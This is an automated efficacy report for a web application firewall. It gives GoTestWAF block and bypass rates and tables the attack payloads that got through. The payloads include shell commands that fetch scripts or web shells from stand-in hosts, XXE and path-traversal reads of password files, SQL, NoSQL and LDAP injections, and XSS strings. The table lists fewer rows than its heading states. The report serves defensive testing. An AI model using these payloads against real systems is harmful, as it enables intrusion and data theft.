# Aegis-WAF efficacy report

Generated 2026-12-20T23:52:17Z by `tests/efficacy.py`.
Aegis commit `961488085bbc89eb77501cfc5d11f31bfe7387b0` (image `aegis-waf:efficacy`, `sha256:13eacc2ca763`), policy `Baseline protection` (built-in, revision 1), Coraza/CRS paranoia level 1, Block mode.

## Attack traffic (GoTestWAF 0.5.8, workers=1)

- Attack test cases: **675** — blocked **408**, bypassed **267**, unresolved 0, failed 0
- GoTestWAF counts test cases, not individual HTTP requests: a case sends one payload
  across encoder/placeholder variants, and counts as blocked only when every variant
  is blocked. Request-level cross-checks are recorded in the JSON report.
- True-positive rate: **60.4%** — bypass rate: **39.6%**
- Per test set: `community` 149/159 blocked, `owasp` 251/502 blocked, `owasp-api` 8/14 blocked
- GoTestWAF's own benign probes: 57 of 141 blocked

### Missed attacks (267)

| request id | test set | test case | placeholder | encoder | payload (truncated) |
| --- | --- | --- | --- | --- | --- |
| attack-1 | community | community-rce | URL | URL | ``curl -L http://ⒼⓄⓄⒼⓁⒺ.ⒸⓄⓂ`` |
| attack-2 | community | community-user-agent | Plain | Plain | `http://lmb1ikpej3yys0gqft8lxewm2d89w5qtgh840sp.burpcollaborator.net/6.17.0.RELEA` |
| attack-3 | community | community-user-agent | Plain | Plain | `Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrom` |
| attack-4 | community | community-user-agent | Plain | Plain | `mercuryboard_user_agent_sql_injection.nasl'` |
| attack-5 | community | community-xss | URL | URL | `alert?.(document?.cookie)` |
| attack-6 | community | community-xss | URL | URL | `alert?.(document?.cookie)` |
| attack-7 | community | community-xss | URL | URL | `alert?.(document?.cookie)` |
| attack-8 | community | community-xss | URL | URL | `&gt;+src+onerror=confirm&amp;lpar;1&amp;rpar;&lt;` |
| attack-9 | community | community-xss | URL | URL | `&gt;+src+onerror=confirm&amp;lpar;1&amp;rpar;&lt;` |
| attack-10 | community | community-xxe | Plain | Plain | `<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY data SYSTEM "netdoc:/etc/passwd">]><` |
| attack-11 | owasp | crlf | Plain | Plain | `%e5%98%8dSet-cookie%3acrlf%3dinjection` |
| attack-12 | owasp | ldap-injection | Base64Flat | Base64Flat | `(&(uid=admin)(!(&(1=0)(userPassword=q))))` |
| attack-13 | owasp | ldap-injection | Base64Flat | Base64Flat | `(&(uid=admin)(!(&(1=0)(userPassword=q))))` |
| attack-14 | owasp | ldap-injection | Base64Flat | Base64Flat | `(&(uid=admin)(!(&(1=0)(userPassword=q))))` |
| attack-15 | owasp | ldap-injection | URL | URL | `(&(uid=admin)(!(&(1=0)(userPassword=q))))` |
| attack-16 | owasp | ldap-injection | Base64Flat | Base64Flat | `*(\|(objectclass=*))` |
| attack-17 | owasp | ldap-injection | Base64Flat | Base64Flat | `*(\|(objectclass=*))` |
| attack-18 | owasp | ldap-injection | Base64Flat | Base64Flat | `*(\|(objectclass=*))` |
| attack-19 | owasp | ldap-injection | URL | URL | `*(\|(objectclass=*))` |
| attack-20 | owasp | ldap-injection | URL | URL | `*(\|(objectclass=*))` |
| attack-21 | owasp | ldap-injection | URL | URL | `*(\|(objectclass=*))` |
| attack-22 | owasp | ldap-injection | Base64Flat | Base64Flat | `userPassword:2.5.13.18:=123` |
| attack-23 | owasp | ldap-injection | Base64Flat | Base64Flat | `userPassword:2.5.13.18:=123` |
| attack-24 | owasp | ldap-injection | Base64Flat | Base64Flat | `userPassword:2.5.13.18:=123` |
| attack-25 | owasp | ldap-injection | URL | URL | `userPassword:2.5.13.18:=123` |
| attack-26 | owasp | ldap-injection | URL | URL | `userPassword:2.5.13.18:=123` |
| attack-27 | owasp | ldap-injection | URL | URL | `userPassword:2.5.13.18:=123` |
| attack-28 | owasp | mail-injection | Base64Flat | Base64Flat | ` V100 CAPABILITY V101 FETCH 4791` |
| attack-29 | owasp | mail-injection | Base64Flat | Base64Flat | ` V100 CAPABILITY V101 FETCH 4791` |
| attack-30 | owasp | mail-injection | Base64Flat | Base64Flat | ` V100 CAPABILITY V101 FETCH 4791` |
| attack-31 | owasp | mail-injection | URL | URL | ` V100 CAPABILITY V101 FETCH 4791` |
| attack-32 | owasp | mail-injection | URL | URL | ` V100 CAPABILITY V101 FETCH 4791` |
| attack-33 | owasp | mail-injection | Base64Flat | Base64Flat | ` QUIT ` |
| attack-34 | owasp | mail-injection | Base64Flat | Base64Flat | ` QUIT ` |
| attack-35 | owasp | mail-injection | Base64Flat | Base64Flat | ` QUIT ` |
| attack-36 | owasp | mail-injection | URL | URL | ` QUIT ` |
| attack-37 | owasp | mail-injection | URL | URL | ` QUIT ` |
| attack-38 | owasp | mail-injection | Base64Flat | Base64Flat | ` RCPT TO: test@evil.com ` |
| attack-39 | owasp | mail-injection | Base64Flat | Base64Flat | ` RCPT TO: test@evil.com ` |
| attack-40 | owasp | mail-injection | Base64Flat | Base64Flat | ` RCPT TO: test@evil.com ` |
| attack-41 | owasp | mail-injection | URL | URL | ` RCPT TO: test@evil.com ` |
| attack-42 | owasp | mail-injection | URL | URL | ` RCPT TO: test@evil.com ` |
| attack-43 | owasp | nosql-injection | Base64Flat | Base64Flat | `db.injection.insert({success:1});` |
| attack-44 | owasp | nosql-injection | Base64Flat | Base64Flat | `db.injection.insert({success:1});` |
| attack-45 | owasp | nosql-injection | Base64Flat | Base64Flat | `db.injection.insert({success:1});` |
| attack-46 | owasp | nosql-injection | Base64Flat | Base64Flat | `db.injection.insert({success:1});` |
| attack-47 | owasp | nosql-injection | URL | URL | `db.injection.insert({success:1});` |
| attack-48 | owasp | nosql-injection | Base64Flat | Base64Flat | `true, $where: '99 == 88'` |
| attack-49 | owasp | nosql-injection | Base64Flat | Base64Flat | `true, $where: '99 == 88'` |
| attack-50 | owasp | nosql-injection | Base64Flat | Base64Flat | `true, $where: '99 == 88'` |
| attack-51 | owasp | nosql-injection | Base64Flat | Base64Flat | `true, $where: '99 == 88'` |
| attack-52 | owasp | nosql-injection | URL | URL | `true, $where: '99 == 88'` |
| attack-53 | owasp | nosql-injection | Base64Flat | Base64Flat | `', $or: [ {}, { 'order':'order` |
| attack-54 | owasp | nosql-injection | Base64Flat | Base64Flat | `', $or: [ {}, { 'order':'order` |
| attack-55 | owasp | nosql-injection | Base64Flat | Base64Flat | `', $or: [ {}, { 'order':'order` |
| attack-56 | owasp | nosql-injection | Base64Flat | Base64Flat | `', $or: [ {}, { 'order':'order` |
| attack-57 | owasp | nosql-injection | URL | URL | `', $or: [ {}, { 'order':'order` |
| attack-58 | owasp | nosql-injection | Base64Flat | Base64Flat | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-59 | owasp | nosql-injection | Base64Flat | Base64Flat | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-60 | owasp | nosql-injection | Base64Flat | Base64Flat | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-61 | owasp | nosql-injection | Base64Flat | Base64Flat | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-62 | owasp | nosql-injection | URL | URL | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-63 | owasp | nosql-injection | URL | URL | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-64 | owasp | nosql-injection | URL | URL | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-65 | owasp | nosql-injection | URL | URL | `;var date = new Date(); do{curDate = new Date();}while(curDate-date` |
| attack-66 | owasp | nosql-injection | Base64Flat | Base64Flat | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-67 | owasp | nosql-injection | Base64Flat | Base64Flat | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-68 | owasp | nosql-injection | Base64Flat | Base64Flat | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-69 | owasp | nosql-injection | Base64Flat | Base64Flat | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-70 | owasp | nosql-injection | URL | URL | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-71 | owasp | nosql-injection | URL | URL | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-72 | owasp | nosql-injection | URL | URL | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-73 | owasp | nosql-injection | URL | URL | `0;var date=new Date(); do{curDate = new Date();}while(curDate-date<10000)` |
| attack-74 | owasp | path-traversal | Base64Flat | Base64Flat | `/static/img/../../etc/passwd` |
| attack-75 | owasp | path-traversal | Base64Flat | Base64Flat | `/static/img/../../etc/passwd` |
| attack-76 | owasp | path-traversal | Base64Flat | Base64Flat | `/static/img/../../etc/passwd` |
| attack-77 | owasp | path-traversal | Base64Flat | Base64Flat | `/static/img/../../etc/passwd` |
| attack-78 | owasp | path-traversal | Base64Flat | Base64Flat | `\\::1\c$\users\default\ntuser.dat` |
| attack-79 | owasp | path-traversal | Base64Flat | Base64Flat | `\\::1\c$\users\default\ntuser.dat` |
| attack-80 | owasp | path-traversal | Base64Flat | Base64Flat | `\\::1\c$\users\default\ntuser.dat` |
| attack-81 | owasp | path-traversal | Base64Flat | Base64Flat | `\\::1\c$\users\default\ntuser.dat` |
| attack-82 | owasp | path-traversal | URL | URL | `\\::1\c$\users\default\ntuser.dat` |
| attack-83 | owasp | path-traversal | URL | URL | `\\::1\c$\users\default\ntuser.dat` |
| attack-84 | owasp | path-traversal | URL | URL | `\\::1\c$\users\default\ntuser.dat` |
| attack-85 | owasp | rce-urlparam | URL | URL | `Ev al ("Ex"&"e"&"cute(""Server.ScriptTimeout=3600:On Error Resume Next:Function ` |
| attack-86 | owasp | rce-urlparam | URL | URL | `Ev al ("Ex"&"e"&"cute(""Server.ScriptTimeout=3600:On Error Resume Next:Function ` |
| attack-87 | owasp | rce-urlparam | URL | URL | `!!python/object/new:exec [import socket; socket.gethostbyname('somehost.burpcoll` |
| attack-88 | owasp | rce-urlparam | URL | URL | `!!python/object/new:exec [import socket; socket.gethostbyname('somehost.burpcoll` |
| attack-89 | owasp | rce-urlpath | URL | URL | `ax--exec=`id`--remote=origin` |
| attack-90 | owasp | rce-urlpath | URL | URL | `; cat /et'c/pa'ss'wd` |
| attack-91 | owasp | rce | Plain | Plain | `ax--exec=`id`--remote=origin` |
| attack-92 | owasp | rce | Plain | Plain | `ax--exec=`id`--remote=origin` |
| attack-93 | owasp | rce | Plain | Plain | `; cat /et'c/pa'ss'wd` |
| attack-94 | owasp | rce | Plain | Plain | `cmd=127.0.0.1 && ls /etc` |
| attack-95 | owasp | shell-injection | Base64Flat | Base64Flat | `;wget http://some_host/sh311.sh` |
| attack-96 | owasp | shell-injection | Base64Flat | Base64Flat | `;wget http://some_host/sh311.sh` |
| attack-97 | owasp | shell-injection | Base64Flat | Base64Flat | `;wget http://some_host/sh311.sh` |
| attack-98 | owasp | shell-injection | URL | URL | `;wget http://some_host/sh311.sh` |
| attack-99 | owasp | shell-injection | Base64Flat | Base64Flat | `\|getent+hosts+somehost.burpcollaborator.net.&` |
| attack-100 | owasp | shell-injection | Base64Flat | Base64Flat | `\|getent+hosts+somehost.burpcollaborator.net.&` |
| attack-101 | owasp | shell-injection | Base64Flat | Base64Flat | `\|getent+hosts+somehost.burpcollaborator.net.&` |
| attack-102 | owasp | shell-injection | URL | URL | `\|getent+hosts+somehost.burpcollaborator.net.&` |
| attack-103 | owasp | shell-injection | URL | URL | `\|getent+hosts+somehost.burpcollaborator.net.&` |
| attack-104 | owasp | shell-injection | URL | URL | `\|getent+hosts+somehost.burpcollaborator.net.&` |
| attack-105 | owasp | shell-injection | Base64Flat | Base64Flat | `;getent$IFS$9hosts$IFS$9somehost.burpcollaborator.net;echo$IFS$9$((3482*7301));` |
| attack-106 | owasp | shell-injection | Base64Flat | Base64Flat | `;getent$IFS$9hosts$IFS$9somehost.burpcollaborator.net;echo$IFS$9$((3482*7301));` |
| attack-107 | owasp | shell-injection | Base64Flat | Base64Flat | `;getent$IFS$9hosts$IFS$9somehost.burpcollaborator.net;echo$IFS$9$((3482*7301));` |
| attack-108 | owasp | shell-injection | Base64Flat | Base64Flat | `\| set /a 3482*7301` |
| attack-109 | owasp | shell-injection | Base64Flat | Base64Flat | `\| set /a 3482*7301` |
| attack-110 | owasp | shell-injection | Base64Flat | Base64Flat | `\| set /a 3482*7301` |
| attack-111 | owasp | shell-injection | URL | URL | `\| set /a 3482*7301` |
| attack-112 | owasp | shell-injection | URL | URL | `\| set /a 3482*7301` |
| attack-113 | owasp | shell-injection | URL | URL | `\| set /a 3482*7301` |
| attack-114 | owasp | sql-injection | Base64Flat | Base64Flat | `(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'%22+` |
| attack-115 | owasp | sql-injection | Base64Flat | Base64Flat | `(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'%22+` |
| attack-116 | owasp | sql-injection | Base64Flat | Base64Flat | `(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'%22+` |
| attack-117 | owasp | sql-injection | Base64Flat | Base64Flat | `(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'%22+` |
| attack-118 | owasp | sql-injection | Base64Flat | Base64Flat | `(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'%22+` |
| attack-119 | owasp | sql-injection | URL | URL | `(select(0)from(select(sleep(15)))v)/*'+(select(0)from(select(sleep(15)))v)+'%22+` |
| attack-120 | owasp | sql-injection | Base64Flat | Base64Flat | `3;/* a */ DECLARE @c varchar(255);/* b */SELECT @c='ping '+master.sys.fn_varbint` |
| attack-121 | owasp | sql-injection | Base64Flat | Base64Flat | `3;/* a */ DECLARE @c varchar(255);/* b */SELECT @c='ping '+master.sys.fn_varbint` |
| attack-122 | owasp | sql-injection | Base64Flat | Base64Flat | `3;/* a */ DECLARE @c varchar(255);/* b */SELECT @c='ping '+master.sys.fn_varbint` |
| attack-123 | owasp | sql-injection | Base64Flat | Base64Flat | `3;/* a */ DECLARE @c varchar(255);/* b */SELECT @c='ping '+master.sys.fn_varbint` |
| attack-124 | owasp | sql-injection | Base64Flat | Base64Flat | `3;/* a */ DECLARE @c varchar(255);/* b */SELECT @c='ping '+master.sys.fn_varbint` |
| attack-125 | owasp | sql-injection | URL | URL | `3;/* a */ DECLARE @c varchar(255);/* b */SELECT @c='ping '+master.sys.fn_varbint` |
| attack-126 | owasp | sql-injection | Base64Flat | Base64Flat | `-1134')  OR JSON_EXTRACT('{''aKER'': 9648}', '$.aKER') = 9648*7799 AND ('QlYa' L` |
| attack-127 | owasp | sql-injection | Base64Flat | Base64Flat | `-1134')  OR JSON_EXTRACT('{''aKER'': 9648}', '$.aKER') = 9648*7799 AND ('QlYa' L` |
| attack-128 | owasp | sql-injection | Base64Flat | Base64Flat | `-1134')  OR JSON_EXTRACT('{''aKER'': 9648}', '$.aKER') = 9648*7799 AND ('QlYa' L` |
| attack-129 | owasp | sql-injection | Base64Flat | Base64Flat | `-1134')  OR JSON_EXTRACT('{''aKER'': 9648}', '$.aKER') = 9648*7799 AND ('QlYa' L` |
| attack-130 | owasp | sql-injection | Base64Flat | Base64Flat | `-1134')  OR JSON_EXTRACT('{''aKER'': 9648}', '$.aKER') = 9648*7799 AND ('QlYa' L` |
| attack-131 | owasp | sql-injection | URL | URL | `-1134')  OR JSON_EXTRACT('{''aKER'': 9648}', '$.aKER') = 9648*7799 AND ('QlYa' L` |
| attack-132 | owasp | sql-injection | Base64Flat | Base64Flat | `123) AND 12=12  AND JSON_DEPTH('{}') != 2521` |
| attack-133 | owasp | sql-injection | Base64Flat | Base64Flat | `123) AND 12=12  AND JSON_DEPTH('{}') != 2521` |
| attack-134 | owasp | sql-injection | Base64Flat | Base64Flat | `123) AND 12=12  AND JSON_DEPTH('{}') != 2521` |
| attack-135 | owasp | sql-injection | Base64Flat | Base64Flat | `123) AND 12=12  AND JSON_DEPTH('{}') != 2521` |
| attack-136 | owasp | sql-injection | Base64Flat | Base64Flat | `123) AND 12=12  AND JSON_DEPTH('{}') != 2521` |
| attack-137 | owasp | sql-injection | URL | URL | `123) AND 12=12  AND JSON_DEPTH('{}') != 2521` |
| attack-138 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="wget http://some_host/shell.txt \| rename shell.txt shell.php"-->` |
| attack-139 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="wget http://some_host/shell.txt \| rename shell.txt shell.php"-->` |
| attack-140 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="wget http://some_host/shell.txt \| rename shell.txt shell.php"-->` |
| attack-141 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="ls" -->` |
| attack-142 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="ls" -->` |
| attack-143 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="ls" -->` |
| attack-144 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="dir" -->` |
| attack-145 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="dir" -->` |
| attack-146 | owasp | ss-include | Base64Flat | Base64Flat | `<!--#exec cmd="dir" -->` |
| attack-147 | owasp | sst-injection | Base64Flat | Base64Flat | `<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")}` |
| attack-148 | owasp | sst-injection | Base64Flat | Base64Flat | `<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")}` |
| attack-149 | owasp | sst-injection | Base64Flat | Base64Flat | `<#assign ex = "freemarker.template.utility.Execute"?new()>${ ex("id")}` |
| attack-150 | owasp | sst-injection | Base64Flat | Base64Flat | `aaaa\u0027%2b#{16*8787}%2b\u0027bbb` |
| attack-151 | owasp | sst-injection | Base64Flat | Base64Flat | `aaaa\u0027%2b#{16*8787}%2b\u0027bbb` |
| attack-152 | owasp | sst-injection | Base64Flat | Base64Flat | `aaaa\u0027%2b#{16*8787}%2b\u0027bbb` |
| attack-153 | owasp | sst-injection | URL | URL | `aaaa\u0027%2b#{16*8787}%2b\u0027bbb` |
| attack-154 | owasp | sst-injection | Base64Flat | Base64Flat | `{{1337*1338}}` |
| attack-155 | owasp | sst-injection | Base64Flat | Base64Flat | `{{1337*1338}}` |
| attack-156 | owasp | sst-injection | Base64Flat | Base64Flat | `{{1337*1338}}` |
| attack-157 | owasp | sst-injection | URL | URL | `{{1337*1338}}` |
| attack-158 | owasp | xml-injection | Plain | Plain | `<!DOCTYPE x SYSTEM "//x/x" > <x>a</x>` |
| attack-159 | owasp | xml-injection | Plain | Plain | `<!DOCTYPE x [ <!ENTITY % y SYSTEM "//y/y" > %y; ]><x>a</x>` |
| attack-160 | owasp | xml-injection | Plain | Plain | `<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "http://host/text.txt" > ` |
| attack-161 | owasp | xml-injection | Plain | Plain | `<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe` |
| attack-162 | owasp | xml-injection | Plain | Plain | `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE x [<!ENTITY % xxe PUBLIC "any_te` |
| attack-163 | owasp | xss-scripting | Base64Flat | Base64Flat | `<body onload=alert('test1')>` |
| attack-164 | owasp | xss-scripting | Base64Flat | Base64Flat | `<body onload=alert('test1')>` |
| attack-165 | owasp | xss-scripting | Base64Flat | Base64Flat | `<body onload=alert('test1')>` |
| attack-166 | owasp | xss-scripting | Base64Flat | Base64Flat | `<IMG SRC=j&#X41vascript:alert('test')>` |
| attack-167 | owasp | xss-scripting | Base64Flat | Base64Flat | `<IMG SRC=j&#X41vascript:alert('test')>` |
| attack-168 | owasp | xss-scripting | Base64Flat | Base64Flat | `<IMG SRC=j&#X41vascript:alert('test')>` |
| attack-169 | owasp | xss-scripting | Base64Flat | Base64Flat | `"onwheel=ead(111)` |
| attack-170 | owasp | xss-scripting | Base64Flat | Base64Flat | `"onwheel=ead(111)` |
| attack-171 | owasp | xss-scripting | Base64Flat | Base64Flat | `"onwheel=ead(111)` |
| attack-172 | owasp | xss-scripting | Base64Flat | Base64Flat | `__proto__[v-if]=_c.constructor('alert(1)')()` |
| attack-173 | owasp | xss-scripting | Base64Flat | Base64Flat | `__proto__[v-if]=_c.constructor('alert(1)')()` |
| attack-174 | owasp | xss-scripting | Base64Flat | Base64Flat | `__proto__[v-if]=_c.constructor('alert(1)')()` |
| attack-175 | owasp | xss-scripting | Base64Flat | Base64Flat | `sometext<svg onload=alert(document.domain)>?mimeType=text/html` |
| attack-176 | owasp | xss-scripting | Base64Flat | Base64Flat | `sometext<svg onload=alert(document.domain)>?mimeType=text/html` |
| attack-177 | owasp | xss-scripting | Base64Flat | Base64Flat | `sometext<svg onload=alert(document.domain)>?mimeType=text/html` |
| attack-178 | owasp | xss-scripting | Base64Flat | Base64Flat | `"));if(!self.x)self.x=!alert(document.domain)}catch(e){}//` |
| attack-179 | owasp | xss-scripting | Base64Flat | Base64Flat | `"));if(!self.x)self.x=!alert(document.domain)}catch(e){}//` |
| attack-180 | owasp | xss-scripting | Base64Flat | Base64Flat | `"));if(!self.x)self.x=!alert(document.domain)}catch(e){}//` |
| attack-181 | owasp | xss-scripting | Base64Flat | Base64Flat | `<img src=x onerror=alert(document.domain)>/all` |
| attack-182 | owasp | xss-scripting | Base64Flat | Base64Flat | `<img src=x onerror=alert(document.domain)>/all` |
| attack-183 | owasp | xss-scripting | Base64Flat | Base64Flat | `<img src=x onerror=alert(document.domain)>/all` |
| attack-184 | owasp | xss-scripting | Base64Flat | Base64Flat | `confirm.call(null,1)` |
| attack-185 | owasp | xss-scripting | Base64Flat | Base64Flat | `confirm.call(null,1)` |
| attack-186 | owasp | xss-scripting | Base64Flat | Base64Flat | `confirm.call(null,1)` |
| attack-187 | owasp | xss-scripting | URL | URL | `confirm.call(null,1)` |
| attack-188 | owasp | xss-scripting | URL | URL | `confirm.call(null,1)` |
| attack-189 | owasp | xss-scripting | URL | URL | `confirm.call(null,1)` |
| attack-190 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('ale'+'rt(document.domain)')` |
| attack-191 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('ale'+'rt(document.domain)')` |
| attack-192 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('ale'+'rt(document.domain)')` |
| attack-193 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('fet'+'ch(document.domain)')` |
| attack-194 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('fet'+'ch(document.domain)')` |
| attack-195 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('fet'+'ch(document.domain)')` |
| attack-196 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('con'+'firm(document.domain)')` |
| attack-197 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('con'+'firm(document.domain)')` |
| attack-198 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('con'+'firm(document.domain)')` |
| attack-199 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('prom'+'pt(document.domain)')` |
| attack-200 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('prom'+'pt(document.domain)')` |
| attack-201 | owasp | xss-scripting | Base64Flat | Base64Flat | `javascript:setInterval('prom'+'pt(document.domain)')` |
| attack-202 | owasp | xss-scripting | Base64Flat | Base64Flat | `alert.call(%20, "XSS");` |
| attack-203 | owasp | xss-scripting | Base64Flat | Base64Flat | `alert.call(%20, "XSS");` |
| attack-204 | owasp | xss-scripting | Base64Flat | Base64Flat | `alert.call(%20, "XSS");` |
| attack-205 | owasp | xss-scripting | URL | URL | `alert.call(%20, "XSS");` |
| attack-206 | owasp | xss-scripting | URL | URL | `alert.call(%20, "XSS");` |
| attack-207 | owasp | xss-scripting | URL | URL | `alert.call(%20, "XSS");` |
| attack-208 | owasp | xss-scripting | Base64Flat | Base64Flat | `(alert)(1)` |
| attack-209 | owasp | xss-scripting | Base64Flat | Base64Flat | `(alert)(1)` |
| attack-210 | owasp | xss-scripting | Base64Flat | Base64Flat | `(alert)(1)` |
| attack-211 | owasp | xss-scripting | URL | URL | `(alert)(1)` |
| attack-212 | owasp | xss-scripting | URL | URL | `(alert)(1)` |
| attack-213 | owasp | xss-scripting | URL | URL | `(alert)(1)` |
| attack-214 | owasp | xss-scripting | Base64Flat | Base64Flat | `<svg/onload=alert(=RND=)//` |
| attack-215 | owasp | xss-scripting | Base64Flat | Base64Flat | `<svg/onload=alert(=RND=)//` |
| attack-216 | owasp | xss-scripting | Base64Flat | Base64Flat | `<svg/onload=alert(=RND=)//` |
| attack-217 | owasp | xss-scripting | Base64Flat | Base64Flat | `"onClick="(prompt)(1)` |
| attack-218 | owasp | xss-scripting | Base64Flat | Base64Flat | `"onClick="(prompt)(1)` |
| attack-219 | owasp | xss-scripting | Base64Flat | Base64Flat | `"onClick="(prompt)(1)` |
| attack-220 | owasp | xss-scripting | Base64Flat | Base64Flat | `'>alert(1)</script><script/1='` |
| attack-221 | owasp | xss-scripting | Base64Flat | Base64Flat | `'>alert(1)</script><script/1='` |
| attack-222 | owasp | xss-scripting | Base64Flat | Base64Flat | `'>alert(1)</script><script/1='` |
| attack-223 | owasp | xss-scripting | Base64Flat | Base64Flat | `"//Onx=""//onfocus=prompt(1)>` |
| attack-224 | owasp | xss-scripting | Base64Flat | Base64Flat | `"//Onx=""//onfocus=prompt(1)>` |
| attack-225 | owasp | xss-scripting | Base64Flat | Base64Flat | `"//Onx=""//onfocus=prompt(1)>` |
| attack-226 | owasp | xss-scripting | Base64Flat | Base64Flat | `"Onx=() onMouSeoVer=prompt(1)>` |
| attack-227 | owasp | xss-scripting | Base64Flat | Base64Flat | `"Onx=() onMouSeoVer=prompt(1)>` |
| attack-228 | owasp | xss-scripting | Base64Flat | Base64Flat | `"Onx=() onMouSeoVer=prompt(1)>` |
| attack-229 | owasp | xss-scripting | Base64Flat | Base64Flat | `"OnCliCk="(prompt`1`)` |
| attack-230 | owasp | xss-scripting | Base64Flat | Base64Flat | `"OnCliCk="(prompt`1`)` |
| attack-231 | owasp | xss-scripting | Base64Flat | Base64Flat | `"OnCliCk="(prompt`1`)` |
| attack-232 | owasp | xss-scripting | Base64Flat | Base64Flat | `prompt.call(null,1)` |
| attack-233 | owasp | xss-scripting | Base64Flat | Base64Flat | `prompt.call(null,1)` |
| attack-234 | owasp | xss-scripting | Base64Flat | Base64Flat | `prompt.call(null,1)` |
| attack-235 | owasp | xss-scripting | URL | URL | `prompt.call(null,1)` |
| attack-236 | owasp | xss-scripting | URL | URL | `prompt.call(null,1)` |
| attack-237 | owasp | xss-scripting | URL | URL | `prompt.call(null,1)` |
| attack-238 | owasp | xss-scripting | Base64Flat | Base64Flat | `alert.apply(null, [1])` |
| attack-239 | owasp | xss-scripting | Base64Flat | Base64Flat | `alert.apply(null, [1])` |
| attack-240 | owasp | xss-scripting | Base64Flat | Base64Flat | `alert.apply(null, [1])` |
| attack-241 | owasp | xss-scripting | URL | URL | `alert.apply(null, [1])` |
| attack-242 | owasp | xss-scripting | URL | URL | `alert.apply(null, [1])` |
| attack-243 | owasp | xss-scripting | URL | URL | `alert.apply(null, [1])` |
| attack-244 | owasp | xss-scripting | Base64Flat | Base64Flat | `&lt;svg/onload&equals;alert(1)&gt;` |
| attack-245 | owasp | xss-scripting | Base64Flat | Base64Flat | `&lt;svg/onload&equals;alert(1)&gt;` |
| attack-246 | owasp | xss-scripting | Base64Flat | Base64Flat | `&lt;svg/onload&equals;alert(1)&gt;` |
| attack-247 | owasp | xss-scripting | Base64Flat | Base64Flat | `\"autof<x>ocus o<x>nfocus=alert<x>(1)//` |
| attack-248 | owasp | xss-scripting | Base64Flat | Base64Flat | `\"autof<x>ocus o<x>nfocus=alert<x>(1)//` |
| attack-249 | owasp | xss-scripting | Base64Flat | Base64Flat | `\"autof<x>ocus o<x>nfocus=alert<x>(1)//` |
| attack-250 | owasp | xss-scripting | Base64Flat | Base64Flat | `"><p only=1337 onmouseenter=window.location.href=//attacker.site>` |
| attack-251 | owasp | xss-scripting | Base64Flat | Base64Flat | `"><p only=1337 onmouseenter=window.location.href=//attacker.site>` |
| attack-252 | owasp | xss-scripting | Base64Flat | Base64Flat | `"><p only=1337 onmouseenter=window.location.href=//attacker.site>` |
| attack-253 | owasp | xss-scripting | Base64Flat | Base64Flat | `"><svg onmouseover="confirm&#0000000040document.domain)` |
| attack-254 | owasp | xss-scripting | Base64Flat | Base64Flat | `"><svg onmouseover="confirm&#0000000040document.domain)` |
| attack-255 | owasp | xss-scripting | Base64Flat | Base64Flat | `"><svg onmouseover="confirm&#0000000040document.domain)` |
| attack-256 | owasp | xss-scripting | Base64Flat | Base64Flat | `<<scr ipt/src=http://xss.com/xss.js></script` |
| attack-257 | owasp | xss-scripting | Base64Flat | Base64Flat | `<<scr ipt/src=http://xss.com/xss.js></script` |
| attack-258 | owasp | xss-scripting | Base64Flat | Base64Flat | `<<scr ipt/src=http://xss.com/xss.js></script` |
| attack-259 | owasp | xss-scripting | Base64Flat | Base64Flat | `'-alert(1)//` |
| attack-260 | owasp | xss-scripting | Base64Flat | Base64Flat | `'-alert(1)//` |
| attack-261 | owasp | xss-scripting | Base64Flat | Base64Flat | `'-alert(1)//` |
| attack-262 | owasp-api | rest | Plain | Plain | `confirm.call(null,1)` |
